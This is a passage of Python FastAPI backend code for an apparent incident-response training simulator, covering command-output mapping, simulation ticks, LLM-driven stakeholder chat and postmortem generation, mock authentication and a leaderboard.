                state.timeline["events"].append(f"{service_name} rolled back to {stable_pr}. False Calm initiated.")
                
                state_changes = {
                    "phase": "false_recovery",
                    "score": 70
                }
            else:
                state.infrastructure["health"] = 95
                output = (
                    f"ROLLBACK COMPLETED: {service_name} reverted to {stable_pr} ({file_name}).\n"
                    f"STATUS: System validation policies complete. Outage resolved.\n"
                    f"TELEMETRY: Metrics completely normal. Error rate: 0.1%. Latency: 120ms."
                )
                state.timeline["events"].append(f"{service_name} rolled back to {stable_pr} and stable.")
                
                state_changes = {
                    "phase": "recovery",
                    "score": 95
                }
                
        # 4. Standard diagnostics formatting
        elif "kubectl get pods" in cmd_clean:
            output = kubectl_pods_output
        elif "kubectl describe pod auth-deployment" in cmd_clean:
            output = kubectl_describe_auth
        elif "kubectl logs postgres-statefulset" in cmd_clean or "logs postgres" in cmd_clean:
            output = kubectl_logs_postgres
        elif "kubectl get events" in cmd_clean:
            output = kubectl_events
        else:
            # Fallback diagnostic representations
            scenario_outputs = scenario.get("scenario_specific_outputs", {})
            matched_output = None
            for key, val in scenario_outputs.items():
                if key in req.command:
                    matched_output = "\n".join(val.values()) if isinstance(val, dict) else str(val)
                    break
                    
            if matched_output:
                output = matched_output
            else:
                if classification == "diagnostic":
                    output = f"[DIAGNOSTIC] Executing `{parsed_cmd}`...\nActive diagnostic trace confirms stable connection boundaries in this node. Check database pools for lock details."
                elif priority == "catastrophic":
                    output = f"[WARNING] Destructive execution `{parsed_cmd}` initiated.\nPotential system degradation logs queued."
                else:
                    output = f"[ACKNOWLEDGED] Operational command `{parsed_cmd}` completed."

    StateManager.save_state(state)
    
    return {
        "outcome": "bad" if intent_failed or (state_changes.get("phase") == "escalation") else "good", 
        "points": 20 if state_changes.get("phase") == "recovery" else 5,
        "terminal_output": output,
        "state_changes": state_changes,
        "tick_id": state.timeline.get("tick_counter", 0)
    }
    


@app.post("/agents/chat")
async def agent_chat(req: AgentChatRequest):
    state = StateManager.get_state(req.scenario_id)
    scenario = StateManager.load_scenario(req.scenario_id, SCENARIOS) or {}
    persona = AGENT_PERSONAS.get(req.agent, AGENT_PERSONAS["teammate"])
    
    if req.is_plan:
        res = PlanEngine.evaluate(state, scenario, req.user_message)
        StateManager.save_state(state)
        return {
            "agent": "cto",
            "name": "CTO",
            "tone": "red",
            "message": f"Plan Evaluated (Score: {res['plan_score']}). {res['feedback']}"
        }
    
    system_prompt = StakeholderEngine.generate_prompt(req.agent, state, scenario, req.user_message)
    formatted_history = [{"role": h.get("role", "user"), "content": h.get("content", "")} for h in req.history[-6:]]
    
    llm_output = llama_mgr.generate(system_prompt, req.user_message, history=formatted_history, max_tokens=120)
    
    # Executive Memory weighting - prioritize promises, ETAs, overconfidence
    msg_lower = req.user_message.lower()
    if any(keyword in msg_lower for keyword in ["promise", "eta", "will be up", "minute", "second", "fixed", "guarantee", "resolved", "soon"]):
        state.stakeholders["executive_memory"].append(f"[PROMISE/ETA] {req.user_message}")
        StateManager.save_state(state)
    elif len(req.user_message.split()) > 4:
        state.stakeholders["executive_memory"].append(req.user_message)
        StateManager.save_state(state)
        
    if len(state.stakeholders["executive_memory"]) > 10:
        state.stakeholders["executive_memory"] = state.stakeholders["executive_memory"][-10:]
        StateManager.save_state(state)
    
    return {"agent": req.agent, "name": persona["name"], "tone": persona["tone"], "message": llm_output}

@app.get("/simulation/tick/{scenario_id}")
def simulation_tick(scenario_id: str, role: str = "swe"):
    """
    Central Emergent Orchestrator Heartbeat.
    Strictly Typed Payload.
    """
    scenario = StateManager.load_scenario(scenario_id, SCENARIOS)
    if not scenario: raise HTTPException(404, "Scenario not found")
    state = StateManager.get_state(scenario_id)
    
    # Run central orchestrator sequence
    spontaneous_events = SimulationOrchestrator.tick(state)
    
    # Check for latent instability (False Recovery detonation)
    if state.infrastructure["latent_instability"] > 80:
        mutations = [
            {"domain": "infrastructure", "key": "health", "value": 40, "operation": "sub"},
            {"domain": "infrastructure", "key": "latent_instability", "value": 0, "operation": "set"}
        ]
        MutationApplier.commit(state, mutations, intent_id="detonation", causal_chain_hash=f"sys_detonation_{state.timeline['tick_counter']}")
        spontaneous_events.append({
            "priority": "critical",
            "type": "chat",
            "sender": "System Alert",
            "message": "CASCADING FAILURE: Accumulated retries have overwhelmed the recovery capacity."
        })

    StateManager.save_state(state)
    
    # Calculate True Metrics
    true_metrics = MetricsEngine.calculate(state, scenario.get("metrics", {}))
    
    # Pass through Noise Engine for Perception Layer
    perceived_metrics = NoiseEngine.apply_noise(state, true_metrics, role)
    perceived_metrics["timestamp"] = {"value": time.time(), "confidence": 1.0, "freshness": "live"}
    
    tool_trust_score = sum(state.tool_reputation.get("datadog", {}).values()) / max(len(state.tool_reputation.get("datadog", {})), 1) if isinstance(state.tool_reputation.get("datadog"), dict) else 1.0
    
    # Attention Economy Modifiers
    ui_modifiers = {
        "disable_autocomplete": state.fatigue["ui_penalty"] > 0.6,
        "disappear_notifications": state.fatigue["ui_penalty"] > 0.8,
        "stack_warnings": state.fatigue["ui_penalty"] > 0.4,
        "mask_logs": state.timeline["tempo"] == "chaos" and state.fatigue["cognitive_load"] > 60,
        "mask_dashboard": state.timeline["tempo"] == "unstable_recovery" and tool_trust_score < 0.5
    }
    
    # Calculate Dynamic Score
    score = int((state.infrastructure["health"] * 0.4) + (state.stakeholders["confidence"] * 0.4) + (state.timeline["mitigation_progress"] * 0.2))
    
    # Assemble payload
    payload = {
        "tick_id": state.timeline.get("tick_counter", 0),
        "metrics": perceived_metrics,
        "spontaneous_events": spontaneous_events,
        "bridge_messages": [],
        "ui_fatigue_modifiers": ui_modifiers,
        "simulation_state": {
            "score": score,
            "status": state.timeline["active_phase"].capitalize(),
            "severity": "SEV0" if state.infrastructure["health"] < 30 else "SEV1",
            "tempo": state.timeline["tempo"]
        },
        "known_unknowns": state.known_unknowns
    }
    
    # Check branches
    if state.timeline["mitigation_progress"] >= 100 or state.infrastructure["health"] == 0:
        ending = BranchEngine.determine_ending(state)
        payload["ending"] = ending
        
    return payload
    
@app.get("/export_replay/{scenario_id}")
def export_replay(scenario_id: str):
    """
    Exports a purely serializable replay artifact.
    Contains no python objects, strictly JSON structures.
    """
    state = StateManager.get_state(scenario_id)
    if not state:
        raise HTTPException(404, "State not found")
        
    KernelInvariants.validate(state)
        
    return {
        "schema_version": API_VERSION,
        "scenario_id": state.scenario_id,
        "snapshots": state.state_snapshots,
        "causality_log": state.causality_log,
        "resolution_records": state.resolution_records,
        "events": state.timeline["events"]
    }

# ─── USER ACCESS & AUTHENTICATION ENDPOINTS (MOCK SECURITY LAYER) ───────────

@app.post("/auth/register")
def auth_register(req: RegisterRequest):
    return {
        "token": f"mock_token_register_{req.username}",
        "user": {
            "username": req.username,
            "name": req.name
        }
    }

@app.post("/auth/login")
def auth_login(req: LoginRequest):
    return {
        "token": f"mock_token_login_{req.username}",
        "user": {
            "username": req.username,
            "name": req.username.capitalize()
        }
    }

@app.post("/auth/logout")
def auth_logout():
    return {"status": "success", "message": "Logged out successfully"}

@app.get("/auth/me")
def auth_me():
    return {
        "username": "anonymous",
        "name": "Operator"
    }

# ─── OPERATIONAL POSTMORTEM AUDIT REPORT GENERATION ─────────────────────────

@app.post("/agents/postmortem")
def agents_postmortem(req: PostmortemRequest):
    role_lower = (req.role or "oncall").lower()
    
    status_str = ('Stabilized & Recovered' if req.score >= 80 else 'Severe Degradation' if req.score >= 50 else 'Catastrophic Down')
    archetype_str = ('Elite Operator / Optimized Mitigation' if req.score >= 80 else 'Tunnel Vision / Panic Rollback' if req.actions and req.score >= 50 else 'Inactivity / Silent Watcher' if not req.actions else 'Reckless Operator')
    
    if role_lower in ["comms", "pr"]:
        role_name = "Corporate Communications and Brand Crisis"
        role_rules = (
            "Do NOT include any references to Kubernetes, CrashLoopBackOffs, databases, or SRE retry storms. "
            "Speak exclusively in public trust, media backlash, HR booth management, and stakeholder PR vocabulary."
        )
    elif role_lower in ["security", "cybersecurity"]:
        role_name = "Digital Forensics & Incident Response (DFIR) Security"
        role_rules = (
            "Do NOT include any references to SRE database pools, Kubernetes replication scaling, or payment gateway retry loops. "
            "Speak exclusively in attack vectors, lateral movement, PAM rotation, VPN termination, firewall isolation, and Duo authentication logs."
        )
    else:
        role_name = "Site Reliability Engineer (SRE) and Infrastructure"
        role_rules = (
            "Speak in database connection limits, Kubernetes pods, CrashLoopBackOffs, memory exhaustion, latencies, and traffic cordons."
        )

    system_prompt = (
        f"You are an elite Lead {role_name} Incident Auditor.\n"
        "Your task is to write a highly detailed, professional, and brutally honest incident autopsy.\n"
        "CRITICAL: You MUST return a strict JSON object with exactly five keys: \"section_1\", \"section_2\", \"section_3\", \"section_4\", and \"section_5\".\n"
        "Do NOT return any markdown headers, surrounding intro, or conclusion. Each value should be a detailed paragraph (3-5 sentences) with realistic scenario-specific context from the logs.\n"
        "Specific role rules:\n"
        f"{role_rules}\n"
        "Provide only the JSON object."
    )

    user_prompt = (
        f"Generate a strict JSON object with \"section_1\", \"section_2\", \"section_3\", \"section_4\", and \"section_5\" matching these sections:\n"
        f"Section 1: Initial Cause & Context (relevance to {req.scenario_title})\n"
        f"Section 2: System/Context Escalation & Outrage\n"
        f"Section 3: Response Actions Taken Timeline\n"
        f"Section 4: Key Risks & Vulnerability Review\n"
        f"Section 5: Tactical Hardening Recommendations\n\n"
        f"Incident Raw Telemetry Logs:\n"
        f"Scenario Description: {req.scenario_description}\n"
        f"Dispatched Actions:\n" + ("\n".join(f"- {a}" for a in req.actions) if req.actions else "- None") + "\n"
        f"Successful Actions:\n" + ("\n".join(f"- {a}" for a in req.successful_actions) if req.successful_actions else "- None") + "\n"
        f"Failed Actions:\n" + ("\n".join(f"- {a}" for a in req.failed_actions) if req.failed_actions else "- None") + "\n"
        f"Discoveries: \n" + ("\n".join(f"- {d}" for d in req.discoveries) if req.discoveries else "- None") + "\n"
        f"Incident Timeline & Traces:\n" + ("\n".join(f"- {t}" for t in req.timeline) if req.timeline else "- None captured")
    )
    
    raw_response = llama_mgr.generate(system_prompt, user_prompt, max_tokens=1000)
    
    # Clean and parse JSON
    def extract_json_or_fallback(raw_response: str) -> dict:
        import re
        raw_response = raw_response.strip()
        try:
            s = raw_response
            if s.startswith("```json"):
                s = s[7:]
            if s.startswith("```"):
                s = s[3:]
            if s.endswith("```"):
                s = s[:-3]
            s = s.strip()
            return json.loads(s)
        except Exception:
            pass

        res = {}
        for i in range(1, 6):
            key = f"section_{i}"
            patterns = [
                rf'"{key}"\s*:\s*"([^"]*)"',
                rf"'{key}'\s*:\s*'([^']*)'",
                rf'"{key}"\s*:\s*([^,\n}}]+)',
                rf'{key}\s*:\s*([^,\n}}]+)'
            ]
            found = False
            for pattern in patterns:
                match = re.search(pattern, raw_response, re.DOTALL | re.IGNORECASE)
                if match:
                    res[key] = match.group(1).strip().strip('"').strip("'")
                    found = True
                    break
            if not found:
                pattern_text = rf'(?:##?\s*{i}\.?|{i}\.\s+)([^\n]+(?:\n(?!\s*(?:##?\s*{i+1}\.?|{i+1}\.\s+))[^\n]+)*)'
                match_text = re.search(pattern_text, raw_response, re.DOTALL | re.IGNORECASE)
                if match_text:
                    res[key] = match_text.group(1).strip()
                else:
                    res[key] = f"Section {i} report details compiled in incident ledger."
        return res

    sections = extract_json_or_fallback(raw_response)
    
    if role_lower in ["comms", "pr"]:
        postmortem_text = (
            f"# COMMUNICATIONS AUDIT: {req.scenario_title} ({req.scenario_severity})\n"
            f"**Strategic Assessment Score:** {req.score}/100\n"
            f"**Public Trust Status:** {status_str}\n"
            f"**Spokesperson Performance Profile:** {archetype_str}\n\n"
            f"## 1. Keynote Statement & Public Reaction Index\n"
            f"{sections.get('section_1', '')}\n\n"
            f"## 2. Corporate Sponsor Backlash & Panic Assessment\n"
            f"{sections.get('section_2', '')}\n\n"
            f"## 3. Media Escalation & Tech Journalism Timeline\n"
            f"{sections.get('section_3', '')}\n\n"
            f"## 4. Internal Stakeholder Pressure (Legal vs CEO)\n"
            f"{sections.get('section_4', '')}\n\n"
            f"## 5. Brand Reputation & Communication Effectiveness\n"
            f"{sections.get('section_5', '')}"
        )
    elif role_lower in ["security", "cybersecurity"]:
        postmortem_text = (
            f"# FORENSIC SECURITY AUTOPSY: {req.scenario_title} ({req.scenario_severity})\n"
            f"**Incident Assessment Score:** {req.score}/100\n"
            f"**Perimeter Containment Status:** {status_str}\n"
            f"**Security Analyst Performance Profile:** {archetype_str}\n\n"
            f"## 1. Initial Access & Attack Vector\n"
            f"{sections.get('section_1', '')}\n\n"
            f"## 2. Blast Radius & Lateral Movement Progress\n"
            f"{sections.get('section_2', '')}\n\n"
            f"## 3. Containment Actions & Session Revocation Timeline\n"
            f"{sections.get('section_3', '')}\n\n"
            f"## 4. Exfiltration Risk & Asset Exposure\n"
            f"{sections.get('section_4', '')}\n\n"
            f"## 5. Compromised Credentials & Hardening Recommendations\n"
            f"{sections.get('section_5', '')}"
        )
    else:
        postmortem_text = (
            f"# OPERATIONAL SRE AUTOPSY: {req.scenario_title} ({req.scenario_severity})\n"
            f"**Incident Assessment Score:** {req.score}/100\n"
            f"**Infrastructure Status:** {status_str}\n"
            f"**Operator Performance Profile:** {archetype_str}\n\n"
            f"## 1. Root Cause & Technical Mechanics\n"
            f"{sections.get('section_1', '')}\n\n"
            f"## 2. Infrastructure Incident Timeline\n"
            f"{sections.get('section_2', '')}\n\n"
            f"## 3. Deploy/Rollback Chain Assessment\n"
            f"{sections.get('section_3', '')}\n\n"
            f"## 4. Perceived vs True Metrics Recovery\n"
            f"{sections.get('section_4', '')}\n\n"
            f"## 5. Mitigation Actions Taken & Effectiveness\n"
            f"{sections.get('section_5', '')}"
        )

    return {"postmortem": postmortem_text}

# ─── PERSISTENT LEADERBOARD METRICS ENGINE ──────────────────────────────────

LEADERBOARD_FILE = os.path.join("data", "leaderboard.json")

def load_leaderboard():
    if not os.path.exists(LEADERBOARD_FILE):
        os.makedirs(os.path.dirname(LEADERBOARD_FILE), exist_ok=True)
        with open(LEADERBOARD_FILE, "w", encoding="utf-8") as f:
            json.dump([], f)
        return []
    try:
        with open(LEADERBOARD_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return []

def save_leaderboard(data):
    os.makedirs(os.path.dirname(LEADERBOARD_FILE), exist_ok=True)
    with open(LEADERBOARD_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)

@app.post("/leaderboard/submit")
def submit_score(req: ScoreSubmitRequest):
    entry = {
        "scenario_id": req.scenario_id,
        "role": req.role,
        "score": req.score,
        "time_taken": req.time_taken,
        "username": req.username,
        "timestamp": time.time()
    }
    scores = load_leaderboard()
    scores.append(entry)
    save_leaderboard(scores)
    return {"status": "success", "entry": entry}

@app.get("/leaderboard")
def get_leaderboard():
    scores = load_leaderboard()
    # Sort by score descending, then time_taken ascending
    scores.sort(key=lambda x: (-x.get("score", 0), x.get("time_taken", 0)))
    return scores

# ─── LEGACY TEAM WORKSPACE & BROADCAST COMPATIBILITY ────────────────────────

@app.post("/agents/broadcast")
def agents_broadcast(req: BroadcastRequest):
    return {
        "manager": {
            "message": "CTO is calling me every 2 minutes. We need a clear status timeline update now."
        },
        "teammate": {
            "message": "Have you verified upstream connection thresholds? Check the DB connection pool metrics."
        },
        "client": {
            "message": "Checkout is failing for all premium users! When will this service recover?"
        },
        "lead": {
            "message": "Double-check diagnostic logs for lock contention patterns before rollbacks."
        }
    }

@app.post("/agents/summarize-alerts")
def summarize_alerts(req: SummarizeAlertsRequest):
    system_prompt = (
        "You are an SRE alert analysis agent. Summarize the following telemetry alerts and logs "
        "into a brief, professional list of key anomalies. Keep it to 3 bullet points."
    )
    user_prompt = "Alert Logs:\n" + "\n".join(req.logs)
    summary_text = llama_mgr.generate(system_prompt, user_prompt, max_tokens=150)
    return {"summary": summary_text}

# ─── SYN5ERGY STARTUP ROUTE AUDIT EVENT HANDLER ────────────────────────────

@app.on_event("startup")
def startup_route_audit():
    print("=" * 60)
    print("SYN5ERGY SYSTEM BOOT - MOUNTED API ROUTES AUDIT")
    print("=" * 60)
    for route in app.routes:
        if hasattr(route, "methods") and route.methods:
            for method in route.methods:
                print(f"[ROUTE] {method} {route.path}")
        else:
            print(f"[ROUTE] GET {route.path}")
    print("=" * 60)